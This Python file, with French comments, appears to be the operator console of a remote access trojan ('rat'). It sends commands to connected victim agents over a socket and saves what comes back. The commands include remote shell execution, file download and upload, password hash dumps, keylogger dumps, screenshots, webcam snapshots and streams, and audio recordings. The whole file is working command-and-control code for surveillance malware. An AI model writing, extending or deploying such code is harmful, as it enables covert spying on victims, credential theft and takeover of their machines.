import base64
import logging
import os
import pathlib
import shlex

from rat.common.protocol import recv_msg, send_msg

log = logging.getLogger(__name__)

OUTPUT_DIR = pathlib.Path("output")

AGENT_COMMANDS = {
    "help": "list commands available on the agent",
    "download": "download <remote_path> — fetch a file from the agent",
    "upload": "upload <local_path> <remote_path> — send a file to the agent",
    "shell": "shell <command> — run a command on the agent",
    "ipconfig": "show network configuration of the agent",
    "screenshot": "take a screenshot of the agent screen",
    "search": "search <pattern> [start_dir] — search for files on the agent",
    "hashdump": "dump password hashes from the agent",
    "keylogger": "keylogger <start|stop|dump> — manage the keylogger",
    "webcam_snapshot": "take a webcam snapshot",
    "webcam_stream": "webcam_stream [duration] — stream webcam video",
    "record_audio": "record_audio [duration] — record audio",
    "back": "return to main menu",
}


# console interactive pour gerer les agents connectes
class Console:
    def __init__(self, session_manager):
        self.sessions = session_manager

    # boucle principale qui lit les commandes
    def run(self):
        log.info("type 'help' for available commands")
        while True:
            try:
                line = input("rat > ").strip()
            except (EOFError, KeyboardInterrupt):
                break
            if not line:
                continue
            parts = line.split(None, 1)
            cmd = parts[0].lower()

            if cmd == "help":
                self._print_main_help()
            elif cmd == "sessions":
                self._list_sessions()
            elif cmd == "interact":
                if len(parts) < 2:
                    log.warning("usage: interact <agent_id>")
                    continue
                try:
                    sid = int(parts[1])
                except ValueError:
                    log.warning("invalid agent id")
                    continue
                self._interact(sid)
            elif cmd == "exit":
                raise SystemExit(0)
            else:
                log.warning("unknown command: %s (type 'help')", cmd)

    # affiche l'aide du menu principal
    def _print_main_help(self):
        log.info("sessions          — list connected agents")
        log.info("interact <id>     — interact with an agent")
        log.info("help              — show this help")
        log.info("exit              — quit the server")

    # liste les agents connectes
    def _list_sessions(self):
        agents = self.sessions.list_all()
        if not agents:
            log.info("no agents connected")
            return
        for s in agents:
            log.info("agent %d  %s:%d", s.id, s.addr[0], s.addr[1])

    # mode interaction avec un agent
    def _interact(self, sid):
        session = self.sessions.get(sid)
        if session is None:
            log.warning("agent %d not found", sid)
            return

        log.info("interacting with agent %d — type 'back' to return", sid)
        while True:
            try:
                line = input(f"rat agent {sid} > ").strip()
            except (EOFError, KeyboardInterrupt):
                break
            if not line:
                continue

            parts = shlex.split(line)
            cmd = parts[0].lower()

            if cmd == "back":
                break

            if cmd == "help":
                for name, desc in AGENT_COMMANDS.items():
                    log.info("  %-20s %s", name, desc)
                continue

            args = self._parse_agent_args(cmd, parts[1:])
            if args is None:
                continue

            msg = {"command": cmd, "args": args}
            try:
                with session.lock:
                    send_msg(session.sock, msg)

                    if cmd == "webcam_stream":
                        self._recv_stream(session.sock)
                    else:
                        response = recv_msg(session.sock)
                        if response is None:
                            log.warning("agent %d disconnected", sid)
                            self.sessions.remove(sid)
                            break
                        self._display_response(cmd, response)
            except (ConnectionResetError, BrokenPipeError, OSError) as exc:
                log.warning("lost connection to agent %d: %s", sid, exc)
                self.sessions.remove(sid)
                break

    # parse les arguments de la commande agent
    def _parse_agent_args(self, cmd, raw_args):
        if cmd == "download":
            if not raw_args:
                log.warning("usage: download <remote_path>")
                return None
            return {"path": raw_args[0]}

        if cmd == "upload":
            if len(raw_args) < 2:
                log.warning("usage: upload <local_path> <remote_path>")
                return None
            local_path = raw_args[0]
            if not os.path.isfile(local_path):
                log.warning("local file not found: %s", local_path)
                return None
            with open(local_path, "rb") as fh:
                data = base64.b64encode(fh.read()).decode()
            return {"path": raw_args[1], "data": data}

        if cmd == "shell":
            if not raw_args:
                log.warning("usage: shell <command>")
                return None
            return {"command": " ".join(raw_args)}

        if cmd == "search":
            if not raw_args:
                log.warning("usage: search <pattern> [start_dir]")
                return None
            args = {"pattern": raw_args[0]}
            if len(raw_args) > 1:
                args["start_dir"] = raw_args[1]
            return args

        if cmd == "keylogger":
            if not raw_args:
                return {"action": "dump"}
            return {"action": raw_args[0]}

        if cmd == "webcam_stream":
            duration = 10
            if raw_args:
                try:
                    duration = int(raw_args[0])
                except ValueError:
                    log.warning("invalid duration, using default 10s")
            return {"duration": duration}

        if cmd == "record_audio":
            duration = 5
            if raw_args:
                try:
                    duration = int(raw_args[0])
                except ValueError:
                    log.warning("invalid duration, using default 5s")
            return {"duration": duration}

        return {}

    # affiche la reponse recue de l'agent
    def _display_response(self, cmd, response):
        if "error" in response:
            log.error("agent error: %s", response["error"])
            return

        if cmd == "help":
            for name, desc in response.get("commands", {}).items():
                log.info("  %-20s %s", name, desc)

        elif cmd == "download":
            OUTPUT_DIR.mkdir(exist_ok=True)
            filename = response.get("filename", "download.bin")
            out_path = OUTPUT_DIR / filename
            out_path.write_bytes(base64.b64decode(response["data"]))
            log.info("saved to %s", out_path)

        elif cmd == "upload":
            log.info("uploaded %d bytes to %s", response.get("written", 0), response.get("path"))

        elif cmd == "shell":
            stdout = response.get("stdout", "")
            stderr = response.get("stderr", "")
            if stdout:
                log.info("%s", stdout.rstrip())
            if stderr:
                log.warning("%s", stderr.rstrip())
            log.info("exit code: %d", response.get("returncode", -1))

        elif cmd in ("ipconfig", "hashdump"):
            for key, val in response.items():
                if key == "files":
                    OUTPUT_DIR.mkdir(exist_ok=True)
                    for fname, fdata in val.items():
                        out_path = OUTPUT_DIR / fname
                        out_path.write_bytes(base64.b64decode(fdata))
                        log.info("saved %s", out_path)
                else:
                    log.info("%s", val)

        elif cmd in ("screenshot", "webcam_snapshot"):
            OUTPUT_DIR.mkdir(exist_ok=True)
            ext = response.get("format", "bin")
            out_path = OUTPUT_DIR / f"{cmd}.{ext}"
            out_path.write_bytes(base64.b64decode(response["data"]))
            log.info("saved to %s", out_path)

        elif cmd == "search":
            matches = response.get("matches", [])
            for m in matches:
                log.info("  %s", m)
            log.info("%d result(s)%s", len(matches), " (truncated)" if response.get("truncated") else "")

        elif cmd == "keylogger":
            status = response.get("status")
            keys = response.get("keys")
            if status:
                log.info("keylogger %s", status)
            if keys is not None:
                log.info("captured keys: %s", keys)

        elif cmd == "record_audio":
            OUTPUT_DIR.mkdir(exist_ok=True)
            out_path = OUTPUT_DIR / "recording.wav"
            out_path.write_bytes(base64.b64decode(response["data"]))
            log.info("saved to %s", out_path)

        else:
            for key, val in response.items():
                log.info("%s: %s", key, val)

    # recoit et sauvegarde les frames du stream webcam
    def _recv_stream(self, sock):
        OUTPUT_DIR.mkdir(exist_ok=True)
        frame_count = 0
        while True:
            msg = recv_msg(sock)
            if msg is None:
                break
            if msg.get("error"):
                log.error("stream error: %s", msg["error"])
                break
            if msg.get("streaming"):
                log.info("stream started, receiving frames...")
                continue
            if msg.get("stream_end"):
                log.info("stream ended, %d frames received", frame_count)
                break
            if "frame" in msg:
                frame_count += 1
                out_path = OUTPUT_DIR / f"frame_{frame_count:04d}.jpg"
                out_path.write_bytes(base64.b64decode(msg["frame"]))
